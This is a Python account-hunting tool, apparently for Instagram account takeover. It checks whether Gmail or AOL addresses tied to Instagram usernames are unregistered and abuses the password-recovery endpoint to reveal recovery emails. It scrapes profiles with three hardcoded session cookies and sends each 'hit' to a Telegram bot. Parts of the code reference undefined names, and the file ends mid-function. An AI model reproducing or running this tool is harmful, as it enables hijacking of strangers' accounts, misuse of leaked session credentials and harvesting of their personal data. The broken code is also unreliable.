import os
import sys
import re
import json
import string
import random
from random import randrange, choice
import hashlib
import uuid
import time
from datetime import datetime
from threading import Thread, Lock
import requests
import urllib.parse
import webbrowser
from colorama import Fore, Style, init
from concurrent.futures import ThreadPoolExecutor, as_completed
import pickle
from itertools import cycle
import httpx
import ssl
from rich.console import Console, Group
from rich.panel import Panel
from rich.prompt import Prompt, IntPrompt
from rich.text import Text
from rich.align import Align
from rich.layout import Layout
from rich.table import Table
from rich.live import Live
from cfonts import render
init(autoreset=True)
console = Console()


RESET = "\033[0m"
MOON_LAVENDER = "\033[38;2;205;180;219m"
BLUSH_PINK    = "\033[38;2;255;200;221m"
BABY_BLUE     = "\033[38;2;189;224;254m"
VANILLA       = "\033[38;2;255;241;230m"
OCEAN_MIST    = "\033[38;2;168;218;220m"
TWILIGHT      = "\033[38;2;90;92;158m"
ROSE_DUST     = "\033[38;2;229;152;155m"
SAGE          = "\033[38;2;204;213;174m"
LILAC_GLOW    = "\033[38;2;228;193;249m"
GOLDEN_HAZE   = "\033[38;2;255;214;165m"


_checking_mail_status = "𝑃𝐴𝑈𝑆𝐸𝐷"
_checking_mail_lock = Lock()

def set_checking_status(status):
    global _checking_mail_status
    with _checking_mail_lock:
        _checking_mail_status = status

def get_checking_status():
    with _checking_mail_lock:
        return _checking_mail_status

_about_session_index = 0
_about_session_lock  = Lock()
hit_lock = Lock()

JISHAN_INFO = {
    "jishan_date_filter": False,
    "jishan_follower_filter": True,
    "jishan_min_followers": 6,
    "jishan_date_min": 2012,
    "jishan_date_maks": 2025,
    "jishan_about_info": True,
    "jishan_country": False
}
CONFIG = {
    "insta_graphql": "https://www.instagram.com/api/graphql",
    "google_url": "https://accounts.google.com",
    "form_type": "application/x-www-form-urlencoded; charset=UTF-8",
    "token_file": "n1rx.txt",
    "output_file": "@jishan_hits.txt",
    "dev": "@Jishanntalkbot",
    "channel": "@J15H4N",
    "domain": "@gmail.com",
    "id_ranges": [
    	(17750001, 279760000, 2012),
        (279760001, 900990000, 2013),
        (900990001, 1629010000, 2014),
        (1629010001, 2369359761, 2015),
        (2369359762, 4239516754, 2016),
        (4239516755, 6345108209, 2017),
        (6345108210, 10016232395, 2018),
        (10016232396, 27238602159, 2019),
        (27238602160, 46464475395, 2020),
        (46464475395, 50289297647, 2021),
        (50289297647, 57464707082, 2022),
        (57464707082, 63313426938, 2023),
        (63313426938, 70134323896, 2024),
        (70313426938, 78313496938, 2025)
    ]
}

hits = 0
bad_insta = 0
bad_email = 0
good_insta = 0
total = 0
follower_0_50 = 0
follower_50_250 = 0
follower_250_plus = 0
min_followers = 0
gmail_check_count = 0
latest_hit_dict = None
ui_lang = None

ABOUT_SESSION_ID  = ""
ABOUT_CSRF_TOKEN  = ""
ABOUT_DS_USER_ID  = ""
ABOUT_COOKIE_STR  = ""

HARDCODED_SESSIONS = [
{
  "csrftoken": "eppoA4ue7RsUiukICVmplawtt9CVOrWd",
  "mid": "ai1JQQAAAAGg2fMJwoGRF77sblML",
  "ig_did": "8477EB9C-14BF-4C08-8C45-7B669E5EEED9",
  "sessionid": "25342065488%3AySN7yKhvLWwnRP%3A15%3AAYgvJGN1NE9ACOnUsLHRF8rfWuYrAJUJhxiojOcLVg",
  "ds_user_id": "25342065488"
},
{
  "csrftoken": "ToANLli24foY5fN2PEBD62y5bzTOxm05",
  "mid": "ai6cXwAAAAGTxKGjL-W7gFeR5ARj",
  "ig_did": "B68E0857-A9D5-4926-A18E-00158DFC2642",
  "sessionid": "19241253954%3AtjEq5nqEO6GNnW%3A2%3AAYhmDB99Y8ZD5THlxU0HlN3uMIXPYvqtHVxl-juFaw",
  "ds_user_id": "19241253954"
},
{
  "csrftoken": "MHzXhNAzLBgoGR5k8bmnHvQ6rpNLRseh",
  "mid": "ai6d1QAAAAGPBNc6j3C7v1RyGBEE",
  "ig_did": "13630520-AF31-46A4-BD20-0CD95C1CD2C7",
  "sessionid": "63124438881%3AU4Ch1jSidUlCws%3A4%3AAYj2zjbRLGnbRbMlJIBJKvo9xewKIoqwr0TsdbkwBg",
  "ds_user_id": "63124438881"
}
]



from rich.panel import Panel
from rich.align import Align
from rich.table import Table
from rich.live import Live
from rich.text import Text

def jishan_login_screen(lang):
    os.system("cls" if os.name == "nt" else "clear")

    title = Text("✦ JISHAN PREMIUM EDITION ✦", style="bold magenta")
    console.print(
        Panel(
            Align.center(title),
            subtitle="[bold hot_pink3]Secure Login[/bold hot_pink3]",
            border_style="bright_magenta",
            padding=(1, 4)
        )
    )




def generate_stats_panel():
    status_text = get_checking_status()

    return f"""
[hot_pink]╭═══════════════ ❀ 𝐋𝐈𝐕𝐄 • 𝐃𝐀𝐒𝐇𝐁𝐎𝐀𝐑𝐃 ❀ ═══════════════╮[/hot_pink]

[pink1]│[/pink1]  💖 [white]𝐇𝐈𝐓𝐒[/white]            ➜[bold hot_pink]{hits}[/bold hot_pink]
[pink1]│[/pink1]  🌸 [white]𝐆𝐎𝐎𝐃 𝐈𝐆[/white]     ➜    [bold green]{good_insta}[/bold green]
[pink1]│[/pink1]  🎀 [white]𝐁𝐀𝐃 𝐌𝐀𝐈𝐋[/white]   ➜     [bold red]{bad_email}[/bold red]

[hot_pink]├──────────────────────────────────────────────┤[/hot_pink]

[pink1]│[/pink1]  ⚡ [white]𝐒𝐓𝐀𝐓𝐔𝐒[/white]
[pink1]│[/pink1]     [bold yellow]{status_text}[/bold yellow]

[hot_pink]├──────────────────────────────────────────────┤[/hot_pink]

[pink1]│[/pink1]  👑 [white]𝐃𝐄𝐕𝐄𝐋𝐎𝐏𝐄𝐑[/white]
[pink1]│[/pink1]     [bold hot_pink]@J15H4NN[/bold hot_pink]

[hot_pink]╰══════════════════════════════════════════════╯[/hot_pink]
"""


def ustats():
    with Live(
        generate_stats_panel(),
        refresh_per_second=8,
        console=console,
        screen=False
    ) as live:
        while True:
            live.update(generate_stats_panel())
            time.sleep(0.15)

def get_country_flag(country_name: str) -> str:
    if not country_name or country_name in ["-", "", "None", ""]:
        return ""

    flags = {
        "Türkiye": "🇹🇷", "Irak": "🇮🇶", "Fransa": "🇫🇷", "Endonezya": "🇮🇩",
        "Arjantin": "🇦🇷", "Almanya": "🇩🇪", "Amerika Birleşik Devletleri": "🇺🇸",
        "Birleşik Krallık": "🇬🇧", "İngiltere": "🇬🇧", "İtalya": "🇮🇹",
        "İspanya": "🇪🇸", "Hollanda": "🇳🇱", "Belçika": "🇧🇪", "İsviçre": "🇨🇭",
        "Avusturya": "🇦🇹", "İsveç": "🇸🇪", "Norveç": "🇳🇴", "Danimarka": "🇩🇰",
        "Finlandiya": "🇫🇮", "Polonya": "🇵🇱", "Rusya": "🇷🇺", "Ukrayna": "🇺🇦",
        "Brezilya": "🇧🇷", "Meksika": "🇲🇽", "Hindistan": "🇮🇳", "Japonya": "🇯🇵",
        "Güney Kore": "🇰🇷", "Avustralya": "🇦🇺", "Kanada": "🇨🇦", "Mısır": "🇪🇬",
        "Suudi Arabistan": "🇸🇦", "Birleşik Arap Emirlikleri": "🇦🇪", "Katar": "🇶🇦",
        "Kuveyt": "🇰🇼", "İran": "🇮🇷", "Yunanistan": "🇬🇷", "Portekiz": "🇵🇹",
        "Romanya": "🇷🇴", "Bulgaristan": "🇧🇬", "Macaristan": "🇭🇺", "Çekya": "🇨🇿",
        "Hırvatistan": "🇭🇷", "Sırbistan": "🇷🇸", "Arnavutluk": "🇦🇱", "Kosova": "🇽🇰",
        "Malezya": "🇲🇾", "Singapur": "🇸🇬", "Tayland": "🇹🇭", "Vietnam": "🇻🇳",
        "Filipinler": "🇵🇭", "Çin": "🇨🇳", "Hong Kong": "🇭🇰", "Tayvan": "🇹🇼",
        "Gürcistan": "🇬🇪", "Azerbaycan": "🇦🇿", "Kazakistan": "🇰🇿", "Özbekistan": "🇺🇿",
        "Pakistan": "🇵🇰", "Bangladeş": "🇧🇩", "Kolombiya": "🇨🇴", "Şili": "🇨🇱",
        "Peru": "🇵🇪", "Venezuela": "🇻🇪", "Güney Afrika": "🇿🇦", "Nijerya": "🇳🇬",
        "Kenya": "🇰🇪", "Fas": "🇲🇦", "Tunus": "🇹🇳", "Cezayir": "🇩🇿",
        "Libya": "🇱🇾", "Sudan": "🇸🇩", "Etyopya": "🇪🇹", "Gana": "🇬🇭",
        "Tanzanya": "🇹🇿", "Uganda": "🇺🇬", "Kamerun": "🇨🇲", "Fildişi Sahili": "🇨🇮",
        "Senegal": "🇸🇳", "Ürdün": "🇯🇴", "Lübnan": "🇱🇧", "Suriye": "🇸🇾",
        "Yemen": "🇾🇪", "Umman": "🇴🇲", "Bahreyn": "🇧🇭", "İsrail": "🇮🇱",
        "Filistin": "🇵🇸", "Afganistan": "🇦🇫", "Sri Lanka": "🇱🇰", "Nepal": "🇳🇵",
        "Myanmar": "🇲🇲", "Kamboçya": "🇰🇭", "Moğolistan": "🇲🇳", "Kırgızistan": "🇰🇬",
        "Tacikistan": "🇹🇯", "Türkmenistan": "🇹🇲", "Yeni Zelanda": "🇳🇿",
        "İrlanda": "🇮🇪", "Slovakya": "🇸🇰", "Slovenya": "🇸🇮",
        "Bosna Hersek": "🇧🇦", "Karadağ": "🇲🇪", "Kuzey Makedonya": "🇲🇰",
        "Moldova": "🇲🇩", "Belarus": "🇧🇾", "Litvanya": "🇱🇹", "Letonya": "🇱🇻",
        "Estonya": "🇪🇪", "Lüksemburg": "🇱🇺", "Malta": "🇲🇹", "Kıbrıs": "🇨🇾",
        "İzlanda": "🇮🇸", "Ermenistan": "🇦🇲", "Ekuador": "🇪🇨", "Bolivya": "🇧🇴",
        "Paraguay": "🇵🇾", "Uruguay": "🇺🇾", "Küba": "🇨🇺", "Dominik Cumhuriyeti": "🇩🇴",
        "Haiti": "🇭🇹", "Porto Riko": "🇵🇷", "Guatemala": "🇬🇹", "Honduras": "🇭🇳",
        "El Salvador": "🇸🇻", "Nikaragua": "🇳🇮", "Kosta Rika": "🇨🇷", "Panama": "🇵🇦",
        "Trinidad ve Tobago": "🇹🇹", "Jamaika": "🇯🇲",
    }

    if country_name in flags:
        return flags[country_name]

    country_lower = country_name.lower()
    for key in flags:
        if key.lower() in country_lower or country_lower in key.lower():
            return flags[key]

    return ""

def _build_cookie_str(s):
    return (
        f"csrftoken={s['csrftoken']}; "
        f"ig_did={s['ig_did']}; "
        f"mid={s['mid']}; "
        f"ds_user_id={s['ds_user_id']}; "
        f"sessionid={s['sessionid']}"
    )

def _next_about_session():
    global _about_session_index, ABOUT_SESSION_ID, ABOUT_CSRF_TOKEN, ABOUT_DS_USER_ID, ABOUT_COOKIE_STR
    with _about_session_lock:
        s = HARDCODED_SESSIONS[_about_session_index % len(HARDCODED_SESSIONS)]
        _about_session_index += 1
    ABOUT_SESSION_ID  = s["sessionid"]
    ABOUT_CSRF_TOKEN  = s["csrftoken"]
    ABOUT_DS_USER_ID  = s["ds_user_id"]
    ABOUT_COOKIE_STR  = _build_cookie_str(s)
    return s

def _random_about_session():
    s = random.choice(HARDCODED_SESSIONS)
    cookie_str = _build_cookie_str(s)
    return s["sessionid"], s["csrftoken"], s["ds_user_id"], cookie_str

ABOUT_WEB_UA      = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36 OPR/128.0.0.0"
about_tokens      = {"fb_dtsg": None, "lsd": None, "rev": "1035271382", "bkv": "61fc9465e13b77eaa110f317859102ba7fb93a0a2bcc08c46473da6713640739"}
about_token_lock  = Lock()

def about_refresh_tokens(cookie_str=None, username="instagram"):
    global about_tokens
    global ABOUT_SESSION_ID, ABOUT_COOKIE_STR
    if not ABOUT_SESSION_ID:
        return False
    _cookie = cookie_str or ABOUT_COOKIE_STR
    try:
        resp = requests.get(
            f"https://www.instagram.com/{username}/",
            headers={
                "User-Agent": ABOUT_WEB_UA,
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7",
                "Accept-Encoding": "gzip, deflate",
                "Cookie": _cookie,
                "Referer": "https://www.instagram.com/",
            }
        )
        html = resp.text
        m  = re.search(r'"f":"([^"]+)"', html)
        m2 = re.search(r'"LSD"[^}]*"token":"([^"]+)"', html)
        m3 = re.search(r'"server_revision":(\d+)', html)
        m4 = re.search(r'__bkv=([a-f0-9]{40,})', html)
        m5 = re.search(r'"hsi":"([^"]+)"', html)
        dyn_m = re.search(r'"__dyn":"([^"]+)"', html)
        csr_m = re.search(r'"__csr":"([^"]+)"', html)
        with about_token_lock:
            if m:     about_tokens["fb_dtsg"] = m.group(1)
            if m2:    about_tokens["lsd"]     = m2.group(1)
            if m3:    about_tokens["rev"]     = m3.group(1)
            if m4:    about_tokens["bkv"]     = m4.group(1)
            if m5:    about_tokens["hsi"]     = m5.group(1)
            if dyn_m: about_tokens["dyn"]     = dyn_m.group(1)
            if csr_m: about_tokens["csr"]     = csr_m.group(1)
        return about_tokens["fb_dtsg"] is not None
    except Exception as ex:
        return False

def about_token_refresher():
    while True:
        try:
            if not about_tokens.get("fb_dtsg"):
                _next_about_session()
                about_refresh_tokens(ABOUT_COOKIE_STR)
            else:
                about_refresh_tokens(ABOUT_COOKIE_STR)
        except:
            pass
        time.sleep(60)

def get_about_account(user_id, username):
    if not about_tokens.get("fb_dtsg"):
        about_refresh_tokens(ABOUT_COOKIE_STR, username)
    result = _try_get_about(user_id, username)
    if result.get("join_date") or result.get("country") or result.get("former_usernames"):
        return result
    try:
        _next_about_session()
        about_refresh_tokens(ABOUT_COOKIE_STR, username)
        result2 = _try_get_about(user_id, username)
        return result2
    except:
        pass
    return result

def _try_get_about(user_id, username):
    try:
        _sid, _csrf, _dsid, _cookie = _random_about_session()
        with about_token_lock:
            fb_dtsg = about_tokens.get("fb_dtsg")
            lsd     = about_tokens.get("lsd") or ''.join(random.choices(string.ascii_letters + string.digits, k=10))
            rev     = about_tokens.get("rev", "1035271382")
            bkv     = about_tokens.get("bkv", "61fc9465e13b77eaa110f317859102ba7fb93a0a2bcc08c46473da6713640739")
        if not fb_dtsg:
            return {"join_date": None, "country": None, "former_usernames": []}
        hsi     = about_tokens.get("hsi", "7618017801523903853")
        dyn     = about_tokens.get("dyn", "7xeUjG1mxu1syUbFp41twpUnwgU7SbzEdF8aUco2qwJxS0DU2wx609vCwjE1EE2Cw8G11wBz81s8hwGxu786a3a1YwBgao6C0Mo2")
        csr     = about_tokens.get("csr", "")
        jazoest = '2' + str(sum(ord(c) for c in fb_dtsg))
        spin_t  = str(int(time.time()))
        post_params = {
            "__d": "www", "__user": "0", "__a": "1", "__req": "15",
            "__hs": "20529.HYP:instagram_web_pkg.2.1...0", "dpr": "1",
            "__ccg": "EXCELLENT", "__rev": rev, "__hsi": hsi,
            "__dyn": dyn, "__csr": csr, "__comet_req": "7",
            "__crn": "comet.igweb.PolarisProfilePostsTabRoute",
            "fb_dtsg": fb_dtsg, "jazoest": jazoest, "lsd": lsd,
            "__spin_r": rev, "__spin_b": "trunk", "__spin_t": spin_t,
            "params": json.dumps({"referer_type": "ProfileMore", "target_user_id": str(user_id)}),
        }
        url = f"https://www.instagram.com/async/wbloks/fetch/?appid=com.bloks.www.ig.about_this_account&type=app&__bkv={bkv}"
        resp = requests.post(url, headers={
            "User-Agent": ABOUT_WEB_UA,
            "Accept": "*/*",
            "Accept-Language": "tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7",
            "Accept-Encoding": "gzip, deflate",
            "Content-Type": "application/x-www-form-urlencoded;charset=UTF-8",
            "Origin": "https://www.instagram.com",
            "Referer": f"https://www.instagram.com/{username}/",
            "Cookie": _cookie,
            "X-CSRFToken": _csrf,
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
        }, data=urllib.parse.urlencode(post_params))
        raw = resp.text
        if raw.startswith("for (;;);"):
            raw = raw[9:]
        parsed = json.loads(raw)
        if parsed.get("error") or parsed.get("status") == "fail":
            with about_token_lock:
                about_tokens["fb_dtsg"] = None
            return {"join_date": None, "country": None, "former_usernames": []}
        result = {"join_date": None, "country": None, "former_usernames": []}
        text_str = json.dumps(parsed, ensure_ascii=False)
        for pat in [r'Katılma tarihi ([A-Za-z\u00c7\u00e7\u011e\u011f\u0130\u0131\u00d6\u00f6\u015e\u015f\u00dc\u00fc]+ \d{4})',
                    r'Date joined ([A-Za-z]+ \d{4})']:
            m = re.search(pat, text_str)
            if m:
                result["join_date"] = m.group(1)
                break
        try:
            data_arr = parsed.get("payload", {}).get("layout", {}).get("bloks_payload", {}).get("data", [])
            for item in data_arr:
                if isinstance(item, dict):
                    d = item.get("data", {})
                    key = d.get("key", "")
                    if "about_this_account_country" in key and "visibility" not in key:
                        result["country"] = d.get("initial", "Paylaşılmadı")
                        break
        except:
            pass
        former = re.findall(r'nceki kullan[^"]*"([a-zA-Z0-9._]{2,30})"', text_str)
        if former:
            result["former_usernames"] = list(set(former))
        return result
    except Exception:
        return {"join_date": None, "country": None, "former_usernames": []}


USER_AGENTS = [
    "Instagram 320.0.0.34.109 Android (33/13; 420dpi; 1080x2340; samsung; SM-A546B; a54x; exynos1380; en_US; 465123678)",
    "Instagram 319.0.0.30.121 Android (31/12; 440dpi; 1080x2400; xiaomi; M2101K6G; sweet; qcom; en_GB; 454782345)",
    "Instagram 322.0.0.45.112 Android (34/14; 480dpi; 1240x2772; OnePlus; CPH2449; ONEPLUS11; qcom; en_US; 489234551)",
    "Instagram 322.0.0.45.112 Android (34/14; 420dpi; 1080x2400; google; Pixel 7; panther; gs201; en_US; 493245782)",
    "Instagram 318.0.0.22.110 Android (29/10; 400dpi; 1080x2310; HUAWEI; ELE-L29; hwELE; kirin980; en_GB; 439875334)",
    "Instagram 320.0.0.34.109 Android (33/13; 440dpi; 1080x2400; vivo; V2145; PD2145; mt6893; en_US; 478932112)",
    "Instagram 321.0.0.28.120 Android (33/13; 420dpi; 1080x2400; samsung; SM-S911B; dm1q; qcom; en_US; 475223914)",
    "Instagram 321.0.0.28.120 Android (33/13; 440dpi; 1080x2400; xiaomi; 2211133G; ruby; mt6983; en_US; 467882419)",
    "Instagram 319.0.0.30.121 Android (32/12; 480dpi; 1080x2412; OnePlus; CPH2413; NE2213; qcom; en_GB; 453228190)",
    "Instagram 318.0.0.22.110 Android (30/11; 420dpi; 1080x2400; realme; RMX3311; serpent; qcom; en_US; 442119875)",
    "Instagram 320.0.0.34.109 Android (33/13; 440dpi; 1080x2340; samsung; SM-M526BR; m52x; qcom; en_US; 483662991)",
    "Instagram 322.0.0.45.112 Android (34/14; 400dpi; 1080x2400; sony; XQ-CT72; pdx234; qcom; en_US; 498722341)",
    "Instagram 319.0.0.30.121 Android (31/12; 420dpi; 1080x2400; oppo; CPH2457; PHB110; mt6895; en_US; 462775910)",
    "Instagram 321.0.0.28.120 Android (33/13; 480dpi; 1080x2340; samsung; SM-A346B; a34x; mt6877; en_GB; 479201567)",
    "Instagram 322.0.0.45.112 Android (34/14; 440dpi; 1080x2400; motorola; XT2303-2; crosby; qcom; en_US; 492874115)",
    "Instagram 318.0.0.22.110 Android (30/11; 420dpi; 1080x2376; honor; FNE-NX9; fne; kirin9000; en_GB; 431597221)",
    "Instagram 320.0.0.34.109 Android (33/13; 400dpi; 1080x2400; xiaomi; 2201117TY; veux; qcom; en_US; 487266531)",
    "Instagram 319.0.0.30.121 Android (32/12; 440dpi; 1080x2340; samsung; SM-M336B; m33x; exynos1280; en_US; 471823650)",
    "Instagram 321.0.0.28.120 Android (33/13; 420dpi; 1080x2400; realme; RMX3710; halo; mt6833; en_GB; 469862234)",
    "Instagram 322.0.0.45.112 Android (34/14; 480dpi; 1440x3120; lg; LM-V600; judyln; qcom; en_US; 499178234)"
]

def r(n):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=n))

_CHECK_EMAIL_UA  = "Instagram 166.0.0.30.120 Android (30/11; 1440dpi; 2560x1440; samsung; SM-G973F; x86_64; tablet; en_US; kirin)"
_CHECK_EMAIL_URL = "https://i.instagram.com/api/v1/users/check_email/"

def rest_web_check_email(email):
    set_checking_status(f"𝐍𝐎𝐖 𝐂𝐇𝐄𝐂𝐊𝐈𝐍𝐆: {email[:20]}...")
    try:
        with httpx.Client(http2=True) as client:
            response = client.post(
                _CHECK_EMAIL_URL,
                data={"email": email},
                headers={
                    "User-Agent": _CHECK_EMAIL_UA,
                    "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                }
            )
            data = response.json()
            result = data.get("allow_shared_email_registration") is True
            set_checking_status(f"{'𝐺𝑂𝑇 🕊️' if result else ' 𝐅𝐔𝐂𝐊𝐄𝐃 🔪'} {email[:20]}...")
            return result
    except:
        set_checking_status("𝐸𝑅𝑅𝑂𝑅 𝑂𝐶𝐶𝑈𝑅𝐸𝐷 💔")
        return False

def get_instagram_profile(username: str):
    ctx = ssl.create_default_context()
    ciphers = (
        "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:"
        "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:"
        "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:"
        "DHE-RSA-AES128-GCM-SHA256:DHE-RSA-AES256-GCM-SHA384"
    )
    ctx.set_ciphers(ciphers)

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Accept": "*/*",
        "Accept-Language": "en-US,en;q=0.9,tr;q=0.8",
        "Sec-Ch-Ua": '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
        "Sec-Ch-Ua-Mobile": "?0",
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "same-origin",
        "x-ig-app-id": "936619743392459",
        "x-ig-www-claim": "0",
        "x-requested-with": "XMLHttpRequest",
        "Referer": f"https://www.instagram.com/{username}/",
    }

    url = f"https://i.instagram.com/api/v1/users/web_profile_info/?username={username}"

    try:
        with httpx.Client(http2=True, verify=ctx, headers=headers) as client:
            response = client.get(url)
            if response.status_code == 200:
                return response.json()
    except Exception:
        pass
    return None

def rest_bloks(email):
    try:
        headers = {
            "User-Agent": "Instagram 368.0.0.45.96 Android (30/11; 440dpi; 1080x2220; Xiaomi/Redmi; 23127PN0CC; begonia; mt6785; ar_EG; 700073482)",
            "Content-Type": "application/x-www-form-urlencoded",
            "x-bloks-version-id": "dbfb0f84b6481f4ec0a033d7947fb45db546b8cee18dde220c4c1eefd3bb3dcb",
            "x-ig-app-id": "567067343352427",
        }
        data = {
            "search_query": email,
            "bloks_versioning_id": "dbfb0f84b6481f4ec0a033d7947fb45db546b8cee18dde220c4c1eefd3bb3dcb"
        }
        r = httpx.Client(http2=True, headers=headers).post(
            "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/",
            data=data
        )
        if f"We sent a link to {email}. Use that link to confirm your account." in r.text:
            return email
        return None
    except Exception:
        return None

_SEND_AJAX_URL = "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/"

def rest_v1(username):
    try:
        payload = {
            "email_or_username": username,
            "flow": "fxcal"
        }
        headers = {
            "User-Agent": "Instagram Android",
            "x-csrftoken": "missing",
            "accept-language": "tr-TR,tr;q=0.9"
        }
        with httpx.Client(http2=True, headers=headers) as c:
            r = c.post(_SEND_AJAX_URL, data=payload)
        try:
            data = r.json()
            response_text = json.dumps(data, ensure_ascii=False)
            if "email " in response_text.lower() or "no user found" in response_text.lower():
                return "-"
            elif '@' in response_text:
                at_index = response_text.find('@')
                before_start = response_text.rfind(' ', 0, at_index) + 1
                before_at = response_text[before_start:at_index]
                after_start = at_index + 1
                after_end = response_text.find(' ', after_start)
                if after_end == -1:
                    after_end = len(response_text)
                after_at = response_text[after_start:after_end]
                return f"{before_at}@{after_at}"
            else:
                return "-"
        except Exception:
            return r.text.strip() or "-"
    except Exception:
        return "-"


def mask_email(email):
    if not email or '@' not in email:
        return "NONE"
    try:
        local, domain = email.split('@', 1)
        if len(local) <= 2:
            return email
        first = local[0]
        last = local[-1]
        stars = '*' * min(5, len(local) - 2)
        return f"{first}{stars}{last}@{domain}"
    except:
        return email


def mask_phone(phone):
    if not phone:
        return "None"
    try:
        phone_str = str(phone).strip()
        if not phone_str:
            return "None"
        if len(phone_str) <= 3:
            return phone_str
        first = phone_str[:2]
        last = phone_str[-2:]
        stars = '*' * min(5, len(phone_str) - 4)
        return f"{first}{stars}{last}"
    except:
        return "NONE"


def caol(email, token, chat_id, user):
    global bad_email
    try:
        if rest_web_check_email(email):
            username_part = email.split('@')[0] if '@' in email else email
            save_aol_hit(username_part, "aol.com", user, token, chat_id)
        else:
            bad_email += 1
    except:
        bad_email += 1


def save_aol_hit(username, domain, user, token, chat_id):
    global hits, total, good_insta, follower_0_50, follower_50_250, follower_250_plus, latest_hit_dict

    with hit_lock:
        user.setdefault('follower_count', 0)
        user.setdefault('following_count', 0)
        user.setdefault('media_count', 0)
        user.setdefault('is_private', False)

    
        new_api_data = get_instagram_profile(username)
        if new_api_data and 'data' in new_api_data and 'user' in new_api_data['data']:
            new_user = new_api_data['data']['user']
            if new_user:
                user['follower_count'] = new_user.get('edge_followed_by', {}).get('count', 0)
                user['following_count'] = new_user.get('edge_follow', {}).get('count', 0)
                user['media_count'] = new_user.get('edge_owner_to_timeline_media', {}).get('count', 0)
                user['is_private'] = new_user.get('is_private', False)

                bio_val = new_user.get('biography')
                if not bio_val and new_user.get('biography_with_entities'):
                    bio_val = new_user['biography_with_entities'].get('raw_text')
                if bio_val is not None:
                    user['biography'] = bio_val
                timeline_data = new_user.get('edge_owner_to_timeline_media')
                if timeline_data:
                    user['edge_owner_to_timeline_media'] = timeline_data

                user['highlight_reel_count'] = new_user.get('highlight_reel_count', 0)

                if new_user.get('category_name'):
                    user['category_name'] = new_user['category_name']
                if new_user.get('business_email'):
                    user['business_email'] = new_user['business_email']
                if new_user.get('business_phone_number'):
                    user['business_phone_number'] = new_user['business_phone_number']
                if new_user.get('external_url'):
                    user['external_url'] = new_user['external_url']
                user['fbid'] = new_user.get('fbid')
                user['has_onboarded_to_text_post_app'] = new_user.get('has_onboarded_to_text_post_app')
                user['is_verified'] = new_user.get('is_verified')
                user['full_name'] = new_user.get('full_name')

        followers = user.get('follower_count', 1)
        user_id = user.get('pk', 'None')
        posts = user.get('media_count', 0)

        hits += 1
        total += 1

        if followers < 50:
            follower_0_50 += 1
        elif followers < 250:
            follower_50_250 += 1
        else:
            follower_250_plus += 1

        category = user.get('category_name')
        category_str = category if category else "None"

   
        reset_result = rest_v1(username)
        if reset_result != "-" and '@' in reset_result:
            masked_email_display = mask_email(reset_result)
        else:
            
            biz_email = user.get('business_email', '')
            if biz_email:
                masked_email_display = mask_email(f"{biz_email}")
            else:
                masked_email_display = "Check from instagram"


        biz_phone = user.get('business_phone_number', '')
        phone_display = mask_phone(biz_phone)

        about = get_about_account(user_id, username)
        join_date = about.get("join_date") or str(gdate(user_id))
        country_name = about.get("country") or "-"
        country_flag = get_country_flag(country_name)
        country_display = f"{country_name} {country_flag}".strip() if country_flag else country_name

        if JISHAN_INFO.get("jishan_country", False):
            if not country_flag or country_name in ["-", "Paylaşılmadı", "None", ""]:
                return
        former = ", ".join(about.get("former_usernames", [])) or "-"

        if ALEX_INFO.get("jisham_about_info", True):
            about_lines = (
                f"✧ ᴅᴀᴛᴇ ᴊᴏɪɴᴇᴅ ➤ {join_date}\n"
                f"✧ ᴄᴏᴜɴᴛʀʏ ➤ {country_display}\n"
                f"✧ ғᴏʀᴍᴇʀ ɴᴀᴍᴇs ➤ {former}\n"
            )
        else:
            about_lines = ""

        latest_hit_dict = {
            "user": f"@{username}",
            "domain": domain,
            "followers": str(followers),
            "country": country_display,
            "year": join_date
        }

        output = f"""
┏━━━━━ 🌸 𝐀𝐎𝐋 • 𝐇𝐈𝐓 🌸 ━━━━━━━┓
❖ 𝑵𝒂𝒎𝒆          ➜ {user.get('full_name', 'Not Specified')}
❖ 𝑼𝒔𝒆𝒓𝒏𝒂𝒎𝒆    ➜ @{username}
❖ 𝑬𝒎𝒂𝒊𝒍          ➜ {username}@aol.com
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
❖ 𝑭𝒐𝒍𝒍𝒐𝒘𝒆𝒓𝒔   ➜ {followers}
❖ 𝑭𝒐𝒍𝒍𝒐𝒘𝒊𝒏𝒈   ➜ {user.get('following_count', 0)}
❖ 𝑷𝒐𝒔𝒕𝒔          ➜ {posts}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
❖ 𝒀𝒆𝒂𝒓  ➜ {join_date}
❖ 𝑷𝒓𝒐𝒇𝒊𝒍𝒆 
https://www.instagram.com/{username}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
🌸 𝐏𝐎𝐖𝐄𝐑𝐄𝐃 𝐁𝐘 ➜ @J15H4NN
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

"""
        with open(CONFIG["output_file"], 'a', encoding='utf-8') as f:
            f.write(output + "\n\n")
        try:
            requests.post(
                f"https://api.telegram.org/bot{token}/sendMessage",
                json={"chat_id": chat_id, "text": output},
                timeout=15
            )
        except:
            pass


def cinstagram(username, token, chat_id, user, session):
    global good_insta, bad_insta
    gmail_address = f"{username}@gmail.com"
    if rest_web_check_email(gmail_address):
        good_insta += 1
        cgmail(gmail_address, token, chat_id, user, session)
    else:
        bad_insta += 1

    aol_address = f"{username}@aol.com"
